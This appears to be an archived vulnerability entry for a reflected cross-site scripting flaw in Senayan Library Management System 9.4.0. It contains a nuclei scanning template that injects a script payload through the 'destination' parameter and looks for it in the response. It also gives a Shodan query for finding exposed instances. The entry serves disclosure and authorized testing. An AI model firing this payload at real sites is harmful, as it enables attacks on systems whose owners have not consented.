---
title: 'slims-xss: Senayan Library Management System v9.4.0(SLIMS 9) - Cross Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: slims
product: Senayan Library Management System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/slims-xss.yaml
biupoc_url: https://poc.biu.life/ti/fGcQNT_w-BF4CCA1hhej8md-2XqOMSfN-eUkAzyMACdTeTEXos5c5AOFxmKPUuwVsnlGIefBiR_2Ccr2dnv4f0PyZuqAWlqll2MR5oLxBv6-vPp_7QMdWoLox_8K7J7aKogQOIaAOQ
references:
- https://vulners.com/zdt/1337DAY-ID-38104
- https://vulmon.com/exploitdetails?qidtp=packetstorm_exploits&qid=8e7b3aee7d339265855c38d4fb54dcea4b3b63d231b8441822ec912ffcdf7b27
- https://scanrepeat.com/vulnerability-database/senayan-library-management-system-cross-site-scripting
- https://github.com/slims/slims9_bulian/issues/122
- https://github.com/slims/slims9_bulian/issues/185
- https://sploitus.com/exploit?id=PACKETSTORM:170324
- https://app.opencve.io/cve/?vendor=slims
- https://vulmon.com/searchpage?q=slims+senayan+library+management+system
---

# slims-xss: Senayan Library Management System v9.4.0(SLIMS 9) - Cross Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fGcQNT_w-BF4CCA1hhej8md-2XqOMSfN-eUkAzyMACdTeTEXos5c5AOFxmKPUuwVsnlGIefBiR_2Ccr2dnv4f0PyZuqAWlqll2MR5oLxBv6-vPp_7QMdWoLox_8K7J7aKogQOIaAOQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Senayan Library Management System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SLIMS 9 was discovered to contain `destination` request parameter that copies the value of an HTML tag attribute which is encapsulated in double quotation marks.

## PoC

```yaml
id: slims-xss

info:
  name: Senayan Library Management System v9.4.0(SLIMS 9) - Cross Site Scripting
  author: arafatansari
  severity: medium
  description: |
    SLIMS 9 was discovered to contain `destination` request parameter that copies the value of an HTML tag attribute which is encapsulated in double quotation marks.
  reference:
    - https://packetstormsecurity.com/files/170182/Senayan-Library-Management-System-9.4.0-Cross-Site-Scripting.html
  classification:
    cpe: cpe:2.3:a:slims:senayan_library_management_system:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: slims
    product: senayan_library_management_system
    shodan-query: http.html:"SLIMS"
  tags: senayan,packetstorm,xss,slims,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/index.php?_csrf_token_645a83a41868941e4692aa31e7235f2=6a50886006f02202a6dac5cfa07bcbfb1e2a6e84&destination=zbuip%22%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3Ejgoihbmmygljgoihbmmygl&logMeIn=Login&memberID=admin&memberPassWord=password&p=member"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '<script>alert(document.domain)</script>'
          - 'SLiMS'
        condition: and

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100a0d534407407a77deb05ccf3701822207ad9fd7820697ee249473fd22a8122d0022100d444b29680f604ab6d70911515c70432b87446ae15fcd4061a8c1646938a4e87:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_slims-xss-senayan-library-management-system-v9-4-0-slims-9-cross-site-scripting.yaml`](../../pocs/2025/2025_slims-xss-senayan-library-management-system-v9-4-0-slims-9-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/slims-xss.yaml
- https://vulners.com/zdt/1337DAY-ID-38104
- https://vulmon.com/exploitdetails?qidtp=packetstorm_exploits&qid=8e7b3aee7d339265855c38d4fb54dcea4b3b63d231b8441822ec912ffcdf7b27
- https://scanrepeat.com/vulnerability-database/senayan-library-management-system-cross-site-scripting
- https://github.com/slims/slims9_bulian/issues/122
- https://github.com/slims/slims9_bulian/issues/185
- https://sploitus.com/exploit?id=PACKETSTORM:170324
- https://app.opencve.io/cve/?vendor=slims
- https://vulmon.com/searchpage?q=slims+senayan+library+management+system
